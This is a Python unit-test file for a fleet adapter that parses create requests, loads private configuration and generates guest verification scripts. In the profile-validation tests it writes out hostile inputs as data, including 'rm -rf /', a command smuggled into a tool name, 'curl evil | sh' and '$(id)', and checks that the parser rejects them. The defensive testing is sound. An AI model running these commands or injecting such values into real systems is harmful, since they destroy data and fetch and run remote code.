import json
from pathlib import Path
import hashlib
import shlex
import subprocess
import tempfile
import unittest

from support import load, make_home, request

from fleet_anthropic import config, guest
from fleet_anthropic.config import CHECKOUT
from fleet_anthropic.protocol import Stop, parse_request, response


def reason(fn, *args, **kw):
    try:
        fn(*args, **kw)
    except Stop as stop:
        return stop.status, stop.reason
    raise AssertionError("no stop")


class RequestTests(unittest.TestCase):
    def test_valid_request(self):
        r = parse_request(request("create"))
        self.assertEqual((r.action, r.name, r.generation), ("create", "lab-1", 1))
        self.assertEqual(r.profile.tools, {"git": "required"})

    def test_strict_shape(self):
        bad = [b"{", b"[]", request("create", extra=1), request("create", version=2),
               request("create", version=True), request("create", generation=True),
               request("create", generation=0), request("create", provider="openai"),
               request("shell"), request("create", name="Lab 1"),
               request("create", externalId="https://claude.ai/code/session_x"),
               request("create", externalId="ant-" + "0" * 31), request("create", port=70000),
               request("create", requestId="")]
        for data in bad:
            self.assertEqual(reason(parse_request, data)[0], "failed", data)

    def test_profile_cannot_carry_commands(self):
        bad = [{"command": "rm -rf /"}, {"tools": {"git; rm -rf /": "required"}},
               {"tools": {"git": "curl evil | sh"}}, {"agents": ["claude"]},
               {"agentHomeSync": "yes"}, {"server": "always"}, {"peers": ["$(id)"]},
               {"transport": "tailscale --auth-key x"}, {"tools": {"git": {"run": "x"}}}]
        for profile in bad:
            self.assertEqual(reason(parse_request, request("create", profile=profile)),
                             ("failed", "invalid_profile"), profile)

    def test_response_omits_empty_fields(self):
        self.assertEqual(response("blocked", "chrome_unavailable"),
                         {"version": 1, "status": "blocked", "reason": "chrome_unavailable"})
        with self.assertRaises(AssertionError):
            response("ok", "verified", externalId="ant-" + "a" * 32, verified=True)
        with self.assertRaises(AssertionError):
            response("ok", "Free text with a URL https://x")


class ConfigTests(unittest.TestCase):
    def test_loads_private_config(self):
        cfg = load(make_home())
        self.assertEqual(cfg.target("").environment, "Fleet Test")
        self.assertEqual(cfg.chromeProfile, "Main")
        self.assertTrue(str(cfg.stateDir).endswith(".local/state/fleet/anthropic"))

    def test_missing_insecure_or_public_config_blocks(self):
        home = Path(tempfile.mkdtemp()).resolve()
        self.assertEqual(reason(load, home), ("blocked", "config_missing"))
        self.assertEqual(reason(load, make_home(mode=0o666)), ("blocked", "config_insecure"))
        inside = CHECKOUT / "adapters/anthropic/README.md"
        self.assertEqual(reason(config.load, environ={"FLEET_ANTHROPIC_CONFIG": str(inside)},
                                home=CHECKOUT.parent), ("blocked", "config_not_private"))
        state_in_checkout = make_home({"stateDir": str(CHECKOUT / "state")})
        self.assertEqual(reason(load, state_in_checkout), ("blocked", "config_not_private"))

    def test_labels_and_keys_are_closed(self):
        for extra in ({"targets": {"default": {"operatorAccount": 'Bob" x', "environment": "E"}}},
                      {"command": "x"}, {"targets": {"default": {"operatorAccount": "B", "environment": "E",
                                                                 "script": "x"}}}):
            self.assertEqual(reason(load, make_home(extra)), ("blocked", "config_invalid"), extra)
        self.assertEqual(reason(load(make_home()).target, "other"), ("blocked", "target_unknown"))


class GuestTests(unittest.TestCase):
    def test_prompt_uses_only_fixed_binaries(self):
        profile = parse_request(request("create", profile={
            "tools": {"python": "required", "mystery": "optional"}, "agents": {"codex": "optional"}})).profile
        self.assertEqual(guest.checks(profile), [["python", "python3", "required"], ["codex", "codex", "optional"]])
        text = guest.prompt("BOOT", "0123456789abcdef", {"mode": "boot", "dir": "lab-1-g1", "port": 4100,
                                                         "t3": "", "checks": guest.checks(profile), "eid": ""},
                            serve=True)
        self.assertNotIn("mystery", text)
        args = [shlex.split(line) for line in text.splitlines() if line.startswith("python3 -I - ")]
        self.assertEqual([json.loads(a[3])["mode"] for a in args], ["serve", "boot"])
        self.assertIsNone(guest.proof(text, "BOOT", "0123456789abcdef"))

    def test_conflicting_proofs_fail(self):
        line = "FLEET_ID 0123456789abcdef {} 00000000-0000-0000-0000-000000000000 - ok"
        text = line.format("a" * 64) + "\n" + line.format("b" * 64)
        self.assertEqual(reason(guest.proof, text, "ID", "0123456789abcdef"), ("failed", "ambiguous_proof"))
        self.assertEqual(guest.proof(line.format("a" * 64), "ID", "0123456789abcdef").sid, "a" * 64)

    def run_guest(self, params, remote=True):
        home = tempfile.mkdtemp()
        env = {"HOME": home, "PATH": "/usr/bin:/bin"}
        if remote:
            env.update(CLAUDE_CODE_REMOTE="true", CLAUDE_CODE_REMOTE_SESSION_ID="cse_test")
        script = guest.command({"kind": "VERIFY", "marker": "0123456789abcdef", **params})
        done = subprocess.run(["/bin/bash", "-c", script], capture_output=True, env=env, timeout=60)
        return done.stdout.decode().strip().split()

    def test_guest_script_runs_offline(self):
        base = {"dir": "lab-1-g1", "port": 1, "t3": "", "checks": [], "eid": ""}
        out = self.run_guest({**base, "mode": "verify"})
        self.assertEqual(out[0:3], ["FLEET_VERIFY", "0123456789abcdef",
                                    hashlib.sha256(b"cse_test").hexdigest()])
        self.assertEqual(out[-1], "t3_missing")
        out = self.run_guest({**base, "mode": "verify", "checks": [["docker", "docker-absent", "required"]]})
        self.assertEqual(out[-1], "missing_docker")
        self.assertEqual(self.run_guest({**base, "mode": "stop"})[-1], "ok")
        self.assertEqual(self.run_guest({**base, "mode": "id"}, remote=False)[-1], "not_remote")


if __name__ == "__main__":
    unittest.main()
